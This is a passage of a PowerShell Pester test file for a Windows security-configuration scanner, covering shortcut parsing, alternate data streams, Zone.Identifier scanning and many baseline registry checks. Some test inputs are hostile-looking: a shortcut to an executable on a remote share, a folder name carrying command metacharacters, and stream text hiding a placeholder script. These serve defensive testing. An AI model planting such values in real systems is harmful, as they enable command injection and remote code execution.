        New-TestLnk -File $script:Lnk -Items @('C:\', 'Windows', 'explorer.exe') -Variables '\\server.invalid\share\b.exe'
        (Get-PlShortcutTarget -Path $script:Lnk).Target | Should -BeExactly '\\server.invalid\share\b.exe'
    }
    It 'names a Store app only when its package is installed, and rates what it is given' {
        $id = [byte[]](@(1, 2, 3) + [System.Text.Encoding]::Unicode.GetBytes("`0Vendor.Tool_1a2b3c4d5e6f7!App`0"))
        Mock Get-PlRegSubKeyNames { 'Vendor.Tool_1.2.3.0_x64__1a2b3c4d5e6f7' }
        New-TestLnk -File $script:Lnk -AppItem $id -Arguments 'one two'
        $r = Get-PlShortcutTarget -Path $script:Lnk
        '{0}|{1}|{2}|{3}' -f $r.Target, $r.App, $r.Arguments, $r.Unread | Should -BeExactly '|Vendor.Tool_1a2b3c4d5e6f7!App|one two|False'
        Mock Get-PlRegSubKeyNames { 'Vendor.Other_1.2.3.0_x64__1a2b3c4d5e6f7' }
        $r = Get-PlShortcutTarget -Path $script:Lnk
        '{0}|{1}|{2}' -f $r.Target, $r.App, $r.Unread | Should -BeExactly '||True'
    }
    It 'never stops at a damaged file' {
        New-TestLnk -File $script:Lnk -Items @('C:\', 'Windows', 'notepad.exe') -Arguments 'abc' -Variables 'C:\x.exe'
        $good = [System.IO.File]::ReadAllBytes($script:Lnk)
        $rnd = [Random]::new(11)
        for ($i = 0; $i -lt 120; $i++) {
            $c = [byte[]]$good.Clone()
            if ($i % 2) { [Array]::Resize([ref]$c, $rnd.Next(0, $good.Length)) } else { for ($k = 0; $k -lt 4; $k++) { $c[$rnd.Next(20, 420)] = [byte]$rnd.Next(256) } }
            [System.IO.File]::WriteAllBytes($script:Lnk, $c)
            { Get-PlShortcutTarget -Path $script:Lnk } | Should -Not -Throw
        }
        [System.IO.File]::WriteAllText($script:Lnk, 'no shortcut')
        (Get-PlShortcutTarget -Path $script:Lnk).Unread | Should -BeTrue
        (Get-PlShortcutTarget -Path (Join-Path $script:LnkDir 'none.lnk')).Unread | Should -BeTrue
    }
}

Describe 'Alternate data streams (1.34.0)' {
    It 'finds the streams of folders in both PowerShells' -Skip:($env:OS -ne 'Windows_NT') {
        $d = Join-Path (Get-Item -LiteralPath $TestDrive).FullName 'st & %TEMP% !x! dir'
        [void][System.IO.Directory]::CreateDirectory((Join-Path $d 'kid'))
        Set-Content -LiteralPath $d -Stream 'self' -Value 'on the folder'
        Set-Content -LiteralPath (Join-Path $d 'kid') -Stream ('note ' + [char]0x3B1) -Value 'on the one in it'
        $m = Get-PlFolderStreams -Path $d
        @($m.Keys | Sort-Object) | Should -Be @($d, (Join-Path $d 'kid'))
        $m[$d][0].Stream | Should -BeExactly 'self'
        $m[$d][0].Length | Should -Be 15
        $m[(Join-Path $d 'kid')][0].Stream | Should -BeExactly ('note ' + [char]0x3B1)
        [string]$env:PL_DIR | Should -BeNullOrEmpty
        Get-PlStreamHead -Path $d -Stream 'self' | Should -BeLike 'on the folder*'
    }
    It 'searches what Zone.Identifier holds beside the lines Windows writes: <Case>' -ForEach @(
        @{ Case = 'the lines alone'; Text = "[ZoneTransfer]`r`nZoneId=3`r`nReferrerUrl=https://example.org/MARK`r`nHostUrl=https://example.org/a?b=MARK`r`n"; Want = $true }
        @{ Case = 'a script behind a line break of its own'; Text = "ZoneId=3`rMARK`r"; Want = $false }
        @{ Case = 'a script on the line of a value'; Text = 'ab=1;MARK'; Want = $false }
        @{ Case = 'a script behind an address'; Text = "HostUrl=https://example.org/ MARK"; Want = $false }
    ) {
        $script:HeadText = $Text
        Mock Get-PlStreamHead { $script:HeadText }
        Mock Get-PlArgHits { if ($Command -like '*MARK*') { 'hit' } }
        Test-PlStreamExpected -Name 'Zone.Identifier' -Length 600 -Path 'C:\a.txt' | Should -Be $Want
    }
    It 'reads bytes and not lines, and finds a script below harmless text' -Skip:($env:OS -ne 'Windows_NT') {
        $f = Join-Path (Get-Item -LiteralPath $TestDrive).FullName 'a.txt'
        [System.IO.File]::WriteAllText($f, 'x')
        Set-Content -LiteralPath $f -Stream 'one' -Value ('A' * 200000) -NoNewline
        (Get-PlStreamHead -Path $f -Stream 'one').Length | Should -Be 65536
        Set-Content -LiteralPath $f -Stream 'two' -Value (((@('harmless') * 40) -join "`r`n") + "`r`nlast line") -NoNewline
        (Get-PlStreamHead -Path $f -Stream 'two') | Should -Match 'last line$'
        Set-Content -LiteralPath $f -Stream 'three' -Value 'wide' -Encoding Unicode -NoNewline
        (Get-PlStreamHead -Path $f -Stream 'three') | Should -BeExactly 'wide'
        Get-PlStreamHead -Path $f -Stream 'none' | Should -BeExactly ''
    }
    It 'does not expect a stream that is longer than what is read of it' {
        Mock Get-PlStreamHead { '[ZoneTransfer]' }
        Test-PlStreamExpected -Name 'Zone.Identifier' -Length 65537 -Path 'C:\a.txt' | Should -BeFalse
        Test-PlStreamExpected -Name 'Zone.Identifier' -Length 65536 -Path 'C:\a.txt' | Should -BeTrue
        Should -Invoke Get-PlStreamHead -Times 1 -Exactly
    }
}

Describe 'Remote Desktop shadowing (1.34.0)' {
    BeforeAll {
        function script:Get-TestShadow([hashtable]$Values) {
            $script:Shadow = $Values
            Mock Get-PlRegState {
                $none = [pscustomobject]@{ Exists = $false; KeyExists = $false; Type = ''; Data = $null }
                if ($Name -ne 'Shadow') { return $none }
                $k = 'local'; if ($Path -like 'HKCU*') { $k = 'user' } elseif ($Path -like '*Policies*') { $k = 'policy' }
                if (-not $script:Shadow.ContainsKey($k)) { return $none }
                return [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = $script:Shadow[$k] }
            }
            return @(Get-PlHideRemote | Where-Object { $_.Name -like 'Remote Desktop shadowing*' })
        }
    }
    It 'lets a computer policy that asks the user decide' {
        @(Get-TestShadow @{ policy = 1; local = 2 }).Count | Should -Be 0
        @(Get-TestShadow @{ policy = 1; user = 2 }).Count | Should -Be 0
        @(Get-TestShadow @{ local = 2 }).Count | Should -Be 1
        @(Get-TestShadow @{ user = 4 }).Count | Should -Be 1
    }
    It 'goes on after a value that is no number' {
        @(Get-TestShadow @{ policy = 'x'; local = 2 }).Count | Should -Be 1
        @(Get-TestShadow @{ policy = ''; local = 2 }).Count | Should -Be 1 -Because 'an empty text is no 0'
    }
}

Describe 'Counts and order of a report (1.34.0)' {
    BeforeAll {
        Initialize-PlState
        $rs = foreach ($p in @(@('MSB-10301', 'Fail'), @('MSB-10303', 'Pass'), @('CRED-LSAPPL', 'Fail'), @('UPD-RECENT', 'Pass'))) { $r = New-PlResult -Check (Get-PlCheckById $p[0]); Set-PlResultStatus $r $p[1]; $r }
        $script:MsbScan = [pscustomobject]@{ Started = (Get-Date); Finished = (Get-Date); Os = (Get-PlOsInfo); IsAdmin = $true; Results = @($rs); Inventory = @(); Score = 50 }
    }
    It 'counts the baseline in a report of the baseline' {
        $w = @(Export-PlReport -Scan $script:MsbScan -BasePath (Join-Path $TestDrive 'msb') -Formats @('Html', 'Markdown', 'Text', 'Json') -Scope (Resolve-PlReportScope -Names @('MSB')))
        $w.Count | Should -Be 4
        [System.IO.File]::ReadAllText((Join-Path $TestDrive 'msb.txt')) | Should -Match 'FINDINGS TO ACT ON \(1\)'
        [System.IO.File]::ReadAllText((Join-Path $TestDrive 'msb.md')) | Should -Match '## Findings to act on \(1\)'
        [System.IO.File]::ReadAllText((Join-Path $TestDrive 'msb.html')) | Should -Match 'Findings to act on \(1\)'
        ([System.IO.File]::ReadAllText((Join-Path $TestDrive 'msb.json')) | ConvertFrom-Json).counts.Fail | Should -Be 1
    }
    It 'leaves it out of the counts of a full report, and says so' {
        $null = Export-PlReport -Scan $script:MsbScan -BasePath (Join-Path $TestDrive 'full') -Formats @('Html', 'Markdown', 'Text', 'Json')
        foreach ($x in @('html', 'md', 'txt')) { [System.IO.File]::ReadAllText((Join-Path $TestDrive ('full.' + $x))) | Should -Match 'The 2 checks of the Microsoft Security Baseline' -Because $x }
        [System.IO.File]::ReadAllText((Join-Path $TestDrive 'full.txt')) | Should -Match 'FINDINGS TO ACT ON \(1\)'
        ([System.IO.File]::ReadAllText((Join-Path $TestDrive 'full.json')) | ConvertFrom-Json).counts.Fail | Should -Be 1
    }
    It 'puts the categories in the order of the catalog, in every PowerShell' {
        (@(Get-PlReportGroups -Rows $script:MsbScan.Results -Property 'CategoryName') | ForEach-Object { $_.Name + ':' + $_.Count }) -join ',' | Should -BeExactly (@((Get-PlCatalog).categories | Where-Object { @('UPD', 'CRED', 'MSB') -contains $_.id } | ForEach-Object { $n = 1; if ($_.id -eq 'MSB') { $n = 2 }; $_.name + ':' + $n }) -join ',')
        (@(Get-PlReportGroups -Rows @([pscustomobject]@{ C = 'z' }, [pscustomobject]@{ C = 'a' }, $null, [pscustomobject]@{ C = 'z' }) -Property 'C') | ForEach-Object { $_.Name + ':' + $_.Count }) -join ',' | Should -BeExactly 'z:2,a:1'
    }
    It 'writes an address in a Markdown report so that it is no link' {
        ConvertTo-PlMdText 'mail a@b.example' | Should -BeExactly 'mail a&#64;b.example'
    }
}

Describe 'Drawing the window on the Basic Display driver (1.34.0)' {
    It 'knows an adapter without a driver of its own from the placeholder every PC has' {
        $cases = @(
            @{ Rows = @(@('0', 'ROOT\BasicDisplay\0000'), @('Count', 1), @('NextInstance', 1)); Want = $false; Because = 'the placeholder alone' }
            @{ Rows = @(@('0', 'ROOT\BasicDisplay\0000'), @('1', 'PCI\VEN_1234&DEV_1111&SUBSYS_11001AF4&REV_02\3&1&0'), @('Count', 2)); Want = $true; Because = 'an adapter beside it' }
            @{ Rows = @(@('0', 'ACPI\PNP0A03\0'), @('Count', 1)); Want = $true; Because = 'an adapter alone' }
            @{ Rows = @(@('INITSTARTFAILED', 1), @('Count', 0)); Want = $false; Because = 'no device at all' }
        )
        foreach ($case in $cases) {
            $script:EnumRows = @($case.Rows | ForEach-Object { [pscustomobject]@{ Name = $_[0]; Data = $_[1] } })
            Mock Get-PlRegValues { $script:EnumRows } -ParameterFilter { $Path -like '*\BasicDisplay\Enum' }
            Test-PlBasicDisplay | Should -Be $case.Want -Because $case.Because
        }
    }
    It 'takes a key that cannot be read for a driver of its own' {
        Mock Get-PlRegValues { return }
        Test-PlBasicDisplay | Should -BeFalse
    }
    It 'draws in software there and nowhere else, and does not animate then' -Skip:($env:OS -ne 'Windows_NT') {
        Add-Type -AssemblyName PresentationCore, PresentationFramework
        $was = [System.Windows.Media.RenderOptions]::ProcessRenderMode
        try {
            [System.Windows.Media.RenderOptions]::ProcessRenderMode = 'Default'
            Mock Test-PlBasicDisplay { $false }
            Initialize-PlWpf
            ([System.Windows.Media.RenderOptions]::ProcessRenderMode).ToString() | Should -Be 'Default'
            Mock Test-PlBasicDisplay { $true }
            Initialize-PlWpf
            ([System.Windows.Media.RenderOptions]::ProcessRenderMode).ToString() | Should -Be 'SoftwareOnly'
            Test-PlMotion | Should -BeFalse
        }
        finally { [System.Windows.Media.RenderOptions]::ProcessRenderMode = $was }
    }
}

Describe 'Checks that passed or failed wrongly, found by asking for proof (1.35.0)' {
    BeforeAll {
        # Judges a check with made-up registry values: "path|name" = data. Everything else is not set.
        function script:Invoke-WithValues([string]$Id, [hashtable]$Values, [int]$Build = 26300) {
            $script:Vals = @{}
            foreach ($k in $Values.Keys) { $script:Vals[$k.ToLowerInvariant()] = $Values[$k] }
            Clear-PlCache
            # The real Windows of this PC, with the build under test.
            $script:FakeOs = (Get-PlOsInfo).PSObject.Copy(); $script:FakeOs.Build = $Build
            Mock Get-PlOsInfo { $script:FakeOs }
            Mock Get-PlRegState {
                $k = ($Path + '|' + $Name).ToLowerInvariant()
                if ($script:Vals.ContainsKey($k)) {
                    if ([string]$script:Vals[$k] -eq 'DENIED') { throw [System.Security.SecurityException]::new('Requested registry access is not allowed.') }
                    $d = $script:Vals[$k]; $t = 'DWord'; if ($d -is [string]) { $t = 'String' }
                    return [pscustomobject]@{ Exists = $true; Data = $d; Type = $t; KeyExists = $true }
                }
                [pscustomobject]@{ Exists = $false; Data = $null; Type = $null; KeyExists = $false }
            }
            Invoke-PlCheck -Check (Get-PlCheckById $Id) -Inventory $null
        }
        # What a registry value that is set to this data is judged as.
        function script:Get-Judged($Target, $Data) { Test-PlTargetPass -Target $Target -State ([pscustomobject]@{ Exists = $true; Type = [string]$Target.type; Data = $Data }) }
        $script:Wsh = 'HKLM\SOFTWARE\Microsoft\Windows Script Host\Settings|'
        $script:Wsh32 = 'HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows Script Host\Settings|'
        $script:Clfs = 'HKLM\SYSTEM\CurrentControlSet\Services\CLFS\Authentication|Mode'
        $script:Teredo = 'HKLM\SYSTEM\CurrentControlSet\Services\iphlpsvc\Teredo|Type'
        $script:TeredoPol = 'HKLM\SOFTWARE\Policies\Microsoft\Windows\TCPIP\v6Transition|Teredo_State'
    }
    It 'fails EXEC-WSH while a user can turn the script host on again' {
        $on = @{ ($script:Wsh + 'Enabled') = 0; ($script:Wsh32 + 'Enabled') = 0 }
        (Invoke-WithValues 'EXEC-WSH' $on).Status | Should -Be 'Fail' -Because 'HKCU Enabled = 1 wins over HKLM Enabled = 0'
        $on[$script:Wsh + 'IgnoreUserSettings'] = 1
        (Invoke-WithValues 'EXEC-WSH' $on).Status | Should -Be 'Fail' -Because 'the 32-bit host has a key of its own'
        $on[$script:Wsh32 + 'IgnoreUserSettings'] = 1
        (Invoke-WithValues 'EXEC-WSH' $on).Status | Should -Be 'Pass'
    }
    It 'reads whether common log files are really checked: Mode <Mode> gives <Want>' -ForEach @(
        @{ Mode = 0; Want = 'Pass' }, @{ Mode = 1; Want = 'Pass' }, @{ Mode = 2; Want = 'Fail' }, @{ Mode = 3; Want = 'Warn' }
        @{ Mode = 7; Want = 'Warn' }, @{ Mode = 'DENIED'; Want = 'NeedsAdmin' }, @{ Mode = $null; Want = 'Warn' }
    ) {
        $v = @{}; if ($null -ne $Mode) { $v[$script:Clfs] = $Mode }
        (Invoke-WithValues 'PLAT-CLFS' $v).Status | Should -Be $Want
    }
    It 'never reads anything but Mode from the key with the secret' {
        $script:Read = New-Object System.Collections.Generic.List[string]
        Mock Get-PlRegState { $script:Read.Add($Path + '|' + $Name); [pscustomobject]@{ Exists = $true; Data = 1; Type = 'DWord'; KeyExists = $true } }
        [void](Get-PlClfsRuntime -Check $null)
        $script:Read -join ';' | Should -BeExactly $script:Clfs
    }
    It 'takes Teredo as off by default since 1803, and sees when a program turned it on' {
        (Invoke-WithValues 'NET-TEREDO' @{}).Status | Should -Be 'Pass'
        (Invoke-WithValues 'NET-TEREDO' @{} 16299).Status | Should -Be 'Fail' -Because 'it was a client by default before 17134'
        (Invoke-WithValues 'NET-TEREDO' @{ $script:Teredo = 4 }).Status | Should -Be 'Pass'
        (Invoke-WithValues 'NET-TEREDO' @{ $script:Teredo = 1 }).Status | Should -Be 'Fail'
        (Invoke-WithValues 'NET-TEREDO' @{ $script:Teredo = 1; $script:TeredoPol = 'Disabled' }).Status | Should -Be 'Pass'
        (Invoke-WithValues 'NET-TEREDO' @{ $script:TeredoPol = 'Default' }).Status | Should -Be 'Pass'
        (Invoke-WithValues 'NET-TEREDO' @{ $script:TeredoPol = 'Client' }).Status | Should -Be 'Fail'
    }
    It 'lets the mDNS policy decide over the local value' {
        $pol = 'HKLM\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient|EnableMDNS'; $loc = 'HKLM\SYSTEM\CurrentControlSet\Services\Dnscache\Parameters|EnableMDNS'
        (Invoke-WithValues 'NET-MDNS' @{}).Status | Should -Be 'Fail'
        (Invoke-WithValues 'NET-MDNS' @{ $loc = 0 }).Status | Should -Be 'Pass'
        (Invoke-WithValues 'NET-MDNS' @{ $pol = 0 }).Status | Should -Be 'Pass'
        (Invoke-WithValues 'NET-MDNS' @{ $pol = 1; $loc = 0 }).Status | Should -Be 'Fail'
    }
    It 'wants the public profile on and blocking before it calls it shielded' {
        $t = @((Get-PlCheckById 'FW-PUBLICSHIELD').targets | ForEach-Object { '{0} {1} {2}' -f $_.profile, $_.prop, $_.rec })
        $t -join ';' | Should -BeExactly 'Public AllowInboundRules False;Public DefaultInboundAction Block;Public Enabled True'
    }
    It 'knows the print service that Windows itself lets impersonate, and no other restricted service' {
        $spool = 'S-1-5-99-216390572-1995538116-3857911515-2404958512-2623887229'
        $script:Pl.IsAdmin = $true
        $script:Grant = '*S-1-5-6,*S-1-5-32-544,*S-1-5-19,*S-1-5-20,*' + $spool
        Mock Get-PlSecPolTable { $m = New-PlMap; $r = New-PlMap; $r['SeImpersonatePrivilege'] = $script:Grant; $m['Privilege Rights'] = $r; $m }
        (Test-PlUserRights -Check $null -Inventory $null).Status | Should -Be 'Pass'
        $script:Grant = '*S-1-5-99-1-2-3-4-5'
        (Test-PlUserRights -Check $null -Inventory $null).Status | Should -Be 'Warn'
    }
    It 'passes a PC that is stricter than the baseline: <Id> <Value>' -ForEach @(
        @{ Id = 'MSB-10505'; Value = 1 }, @{ Id = 'MSB-10519'; Value = 1 }, @{ Id = 'MSB-10533'; Value = 1 }, @{ Id = 'MSB-10841'; Value = 196608 }
        @{ Id = 'MSB-10845'; Value = 3 }, @{ Id = 'MSB-10854'; Value = 0 }, @{ Id = 'MSB-10904'; Value = 0 }, @{ Id = 'MSB-11058'; Value = 1 }, @{ Id = 'MSB-10701'; Value = 1 }
    ) {
        $t = @((Get-PlCheckById $Id).targets)[0]
        (Get-Judged $t $Value) | Should -Be 'Pass'
        (Get-Judged $t $t.rec) | Should -Be 'Pass'
        (Get-Judged $t 77) | Should -Be 'Fail'
    }
    It 'wants credentials, not a click, for Administrator protection' {
        $t = @((Get-PlCheckById 'MSB-10232').targets)[0]
        (Get-Judged $t 1) | Should -Be 'Pass'
        (Get-Judged $t 2) | Should -Be 'Fail'
    }
    It 'takes a value that Microsoft removes as done when it is not there' {
        $k = 'HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging|EnableScriptBlockInvocationLogging'
        (Invoke-WithValues 'MSB-11006' @{}).Status | Should -Be 'Pass'
        (Invoke-WithValues 'MSB-11006' @{ $k = 0 }).Status | Should -Be 'Pass'
        (Invoke-WithValues 'MSB-11006' @{ $k = 1 }).Status | Should -Be 'Fail'
    }
    It 'judges settings of a domain in a domain only: <Id>' -ForEach @(
        @{ Id = 'MSB-10202' }, @{ Id = 'MSB-10203' }, @{ Id = 'MSB-10204' }, @{ Id = 'MSB-10205' }, @{ Id = 'MSB-10207' }
        @{ Id = 'MSB-10652' }, @{ Id = 'MSB-10655' }, @{ Id = 'MSB-10686' }, @{ Id = 'MSB-10687' }
    ) {
        $script:FakeOs = (Get-PlOsInfo).PSObject.Copy(); $script:FakeOs.DomainJoined = $false; $script:FakeOs.Family = 'Enterprise'
        Mock Get-PlOsInfo { $script:FakeOs }
        (Test-PlApplies -Check (Get-PlCheckById $Id)).Applies | Should -BeFalse
        $script:FakeOs.DomainJoined = $true
        (Test-PlApplies -Check (Get-PlCheckById $Id)).Applies | Should -BeTrue
    }
    It 'keeps the settings of the KDC on a PC, as Windows 11 has one of its own' {
        foreach ($i in 10730..10734) { Get-PlField (Get-PlField (Get-PlCheckById "MSB-$i") 'applies') 'service' $null | Should -BeNullOrEmpty }
        Get-PlField (Get-PlField (Get-PlCheckById 'MSB-10702') 'applies') 'service' $null | Should -BeExactly 'NTDS'
    }
    It 'judges what is not Defender Antivirus beside another antivirus too: <Id>' -ForEach @(
        @{ Id = 'MSB-11040' }, @{ Id = 'MSB-11041' }, @{ Id = 'MSB-11042' }, @{ Id = 'MSB-11043' }, @{ Id = 'MSB-11069' }
    ) {
        Get-PlField (Get-PlField (Get-PlCheckById $Id) 'applies') 'defender' $null | Should -BeNullOrEmpty
    }
    It 'says for each such baseline item that it counts after a restart' {
        foreach ($i in 10621, 10622, 10672, 10673, 10674, 10697, 10698, 10714) { [bool](Get-PlCheckById "MSB-$i").reboot | Should -BeTrue -Because "MSB-$i" }
    }
    It 'knows the update that brought a setting: <Id> on <Build>.<Ubr>' -ForEach @(
        @{ Id = 'NET-TDI'; Build = 26100; Ubr = 8874; Ok = $false }, @{ Id = 'NET-TDI'; Build = 26100; Ubr = 8875; Ok = $true }, @{ Id = 'NET-TDI'; Build = 26300; Ubr = 1; Ok = $true }
        @{ Id = 'NET-WPRANK'; Build = 26200; Ubr = 8736; Ok = $false }, @{ Id = 'NET-WPRANK'; Build = 26200; Ubr = 8737; Ok = $true }
        @{ Id = 'NET-IPPCERT'; Build = 26100; Ubr = 3322; Ok = $false }, @{ Id = 'NET-IPPCERT'; Build = 26200; Ubr = 1; Ok = $true }
        @{ Id = 'RA-RDPLOCKDISC'; Build = 19045; Ubr = 4528; Ok = $false }, @{ Id = 'RA-RDPLOCKDISC'; Build = 19045; Ubr = 4529; Ok = $true }
        @{ Id = 'EXEC-IE11'; Build = 17763; Ubr = 1728; Ok = $true }, @{ Id = 'EXEC-IE11'; Build = 17763; Ubr = 1727; Ok = $false }, @{ Id = 'EXEC-IE11'; Build = 19045; Ubr = 1; Ok = $true }
        @{ Id = 'LOCK-SHELLEXT'; Build = 22631; Ubr = 1; Ok = $true }, @{ Id = 'LOCK-SHELLEXT'; Build = 26100; Ubr = 1; Ok = $false }
    ) {
        $script:FakeOs = (Get-PlOsInfo).PSObject.Copy(); $script:FakeOs.Build = $Build; $script:FakeOs.Ubr = $Ubr; $script:FakeOs.Family = 'Enterprise'
        Mock Get-PlOsInfo { $script:FakeOs }
        (Test-PlApplies -Check (Get-PlCheckById $Id)).Applies | Should -Be $Ok
    }
    It 'names the day of the update for the release that got it later' {
        $c = (Get-PlCheckById 'RA-RDPLOCKDISC').applies.minUpdate
        (Test-PlMinUpdate -Condition $c -Build 19045 -Ubr 1).Reason | Should -Match '2024-06-11'
        (Test-PlMinUpdate -Condition $c -Build 22631 -Ubr 1).Reason | Should -Match '2024-05-14'
    }
    It 'takes EnableCertPaddingCheck under any type, and still warns about other settings' {
        $t = @((Get-PlCheckById 'EXEC-CERTPAD').targets)[0]
        $s = [pscustomobject]@{ Exists = $true; Type = 'String'; Data = '1' }
        Test-PlTargetPass -Target $t -State $s | Should -Be 'Pass'
        Test-PlTargetPass -Target @((Get-PlCheckById 'PLAT-SEHOP').targets)[0] -State ([pscustomobject]@{ Exists = $true; Type = 'String'; Data = '0' }) | Should -Be 'Warn'
    }
    It 'passes a TLS version that is switched off, with or without DisabledByDefault' {
        $v = @{}
        foreach ($p in 'TLS 1.0', 'TLS 1.1') { foreach ($s in 'Client', 'Server') { $v["HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\SCHANNEL\Protocols\$p\$s|Enabled"] = 0 } }
        (Invoke-WithValues 'NET-TLSLEGACY' $v).Status | Should -Be 'Pass'
        $v['HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\SCHANNEL\Protocols\TLS 1.0\Client|Enabled'] = 1
        (Invoke-WithValues 'NET-TLSLEGACY' $v).Status | Should -Be 'Fail'
        (Invoke-WithValues 'NET-TLSLEGACY' @{}).Status | Should -Be 'Fail'
    }
    It 'takes the default of remote SAM written out, and not the audit-only mode' {
        $k = 'HKLM\SYSTEM\CurrentControlSet\Control\Lsa|'
        (Invoke-WithValues 'NET-REMOTESAM' @{ ($k + 'RestrictRemoteSAM') = 'O:SYG:SYD:(A;;RC;;;BA)' }).Status | Should -Be 'Pass'
        (Invoke-WithValues 'NET-REMOTESAM' @{ ($k + 'RestrictRemoteSAM') = 'O:BAG:BAD:(A;;RC;;;WD)' }).Status | Should -Be 'Fail'
        (Invoke-WithValues 'NET-REMOTESAM' @{ ($k + 'RestrictRemoteSamAuditOnlyMode') = 1 }).Status | Should -Be 'Fail'
        (Invoke-WithValues 'NET-REMOTESAM' @{}).Status | Should -Be 'Pass'
    }
    It 'wants SEHOP written, as 32-bit programs do not have it by default' {
        (Invoke-WithValues 'PLAT-SEHOP' @{}).Status | Should -Be 'Fail'
        (Invoke-WithValues 'PLAT-SEHOP' @{ 'HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\kernel|DisableExceptionChainValidation' = 0 }).Status | Should -Be 'Pass'
    }
    It 'reads the policy for developer mode as well' {
        $pol = 'HKLM\SOFTWARE\Policies\Microsoft\Windows\Appx|AllowDevelopmentWithoutDevLicense'; $loc = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\AppModelUnlock|AllowDevelopmentWithoutDevLicense'
        (Invoke-WithValues 'PRIV-DEVMODE' @{}).Status | Should -Be 'Pass'
        (Invoke-WithValues 'PRIV-DEVMODE' @{ $pol = 1 }).Status | Should -Be 'Fail'
        (Invoke-WithValues 'PRIV-DEVMODE' @{ $pol = 0; $loc = 1 }).Status | Should -Be 'Pass'
        (Invoke-WithValues 'PRIV-DEVMODE' @{ $loc = 1 }).Status | Should -Be 'Fail'
    }
    It 'counts Pro for Workstations among the editions that block guest logons' {
        $script:FakeOs = (Get-PlOsInfo).PSObject.Copy(); $script:FakeOs.Build = 19045; $script:FakeOs.EditionId = 'ProfessionalWorkstation'
        Mock Get-PlOsInfo { $script:FakeOs }
        Mock Get-PlSmbState { [pscustomobject]@{ Exists = $true; Value = $false } }
        Get-PlSmbGuestLocal | Should -Be 0
        $script:FakeOs.EditionId = 'Professional'
        Get-PlSmbGuestLocal | Should -BeNullOrEmpty
        $script:FakeOs.EditionId = 'ProfessionalWorkstation'
        Mock Get-PlSmbState { [pscustomobject]@{ Exists = $true; Value = $true } }
        Get-PlSmbGuestLocal | Should -Be 1
    }
    It 'asks for both rights before it calls local accounts shut out' {
        Mock Get-PlSecPolTable { $m = New-PlMap; $r = New-PlMap; foreach ($k in $script:Rights.Keys) { $r[$k] = $script:Rights[$k] }; $m['Privilege Rights'] = $r; $m }
        $script:Rights = @{ SeDenyNetworkLogonRight = '*S-1-5-114' }
        $r = Test-PlDenyNetworkLocal -Check $null -Inventory $null
        $r.Status | Should -Be 'Fail'
        $r.Current | Should -Match 'Remote Desktop'
        $script:Rights = @{ SeDenyNetworkLogonRight = '*S-1-5-114'; SeDenyRemoteInteractiveLogonRight = '*S-1-5-113' }
        (Test-PlDenyNetworkLocal -Check $null -Inventory $null).Status | Should -Be 'Pass'
    }
    It 'knows the Office that does not follow policies: <Ids>' -ForEach @(
        @{ Ids = 'O365BusinessRetail'; Want = $false }, @{ Ids = 'O365ProPlusRetail'; Want = $true }, @{ Ids = 'O365BusinessRetail,VisioProRetail'; Want = $true }, @{ Ids = ''; Want = $true }
    ) {
        Mock Test-PlOfficeInstalled { $true }
        $script:Ids = $Ids
        Mock Get-PlRegValue { $script:Ids }
        Test-PlOfficePolicies | Should -Be $Want
    }
    It 'warns when the user has a program of their own for script files' {
        $c = Get-PlCheckById 'EXEC-SCRIPTASSOC'
        $script:Mine = @{}
        Mock Get-PlRegState { if ($script:Mine.ContainsKey($Path)) { return [pscustomobject]@{ Exists = $true; Data = $script:Mine[$Path]; Type = 'String' } }; [pscustomobject]@{ Exists = $false; Data = $null; Type = $null } }
        (Get-PlScriptAssocUser -Check $c).Status | Should -Be 'Pass'
        $script:Mine = @{ 'HKCU\Software\Classes\VBSFile\Shell\Open\Command' = 'wscript.exe "%1"' }
        (Get-PlScriptAssocUser -Check $c).Status | Should -Be 'Warn'
        $script:Mine = @{ 'HKCU\Software\Classes\.js' = 'mytool' }
        (Get-PlScriptAssocUser -Check $c).Detail | Should -Match '\.js opens as mytool'
        $script:Mine = @{ 'HKCU\Software\Classes\.js' = 'JSFile'; 'HKCU\Software\Classes\JSFile\Shell\Open\Command' = '%SystemRoot%\System32\notepad.exe "%1"' }
        (Get-PlScriptAssocUser -Check $c).Status | Should -Be 'Pass'
    }
    It 'does not call Defender open when configuration protection has taken over' {
        Mock Get-PlMpStatus { [pscustomobject]@{ IsTamperProtected = $false; TamperProtectionSource = 'ATP'; ControlledConfigurationState = $script:Cc } }
        $script:Cc = 'Enabled'
        (Test-PlTamperProtection -Check $null -Inventory $null).Status | Should -Be 'Info'
        foreach ($v in '', 'Disabled', '0', 'NotConfigured') { $script:Cc = $v; (Test-PlTamperProtection -Check $null -Inventory $null).Status | Should -Be 'Fail' -Because "'$v'" }
    }
    It 'says that a Sysmon that never started is not running' {
        Mock Get-PlServiceTable { @{ SYSMON64 = [pscustomobject]@{ Name = 'Sysmon64'; State = $script:SysState } } }
        $script:SysState = 'Stopped'; (Test-PlSysmon -Check $null -Inventory $null).Current | Should -Match '^Installed, not running'
        $script:SysState = 'Running'; (Test-PlSysmon -Check $null -Inventory $null).Current | Should -Match '^Present'
    }
    It 'sees a full dump that is asked for by flags' {
        $w = 'HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting\LocalDumps|'
        Mock Test-PlRegKey { $false }
        Mock Find-PlLsassDumpFile { return }
        (Invoke-WithValues 'CRED-LSADUMP' @{ ($w + 'DumpType') = 0; ($w + 'CustomDumpFlags') = 2 }).Status | Should -Be 'Warn'
        (Invoke-WithValues 'CRED-LSADUMP' @{ ($w + 'DumpType') = 0; ($w + 'CustomDumpFlags') = 1 }).Status | Should -Be 'Pass'
        (Invoke-WithValues 'CRED-LSADUMP' @{ ($w + 'DumpType') = 2 }).Status | Should -Be 'Warn'
    }
}

Describe 'The IP protocol settings (NetProto, 1.35.0)' {
    BeforeEach {
        # The key Tcpip\Parameters as this test sees it. Without these two the test would write to the PC it runs on.
        $script:Tcp = @{}
        Mock Get-PlRegState { if ($script:Tcp.ContainsKey($Name)) { return [pscustomobject]@{ Exists = $true; KeyExists = $true; Type = 'DWord'; Data = $script:Tcp[$Name] } }; return [pscustomobject]@{ Exists = $false; KeyExists = $true; Type = $null; Data = $null } }
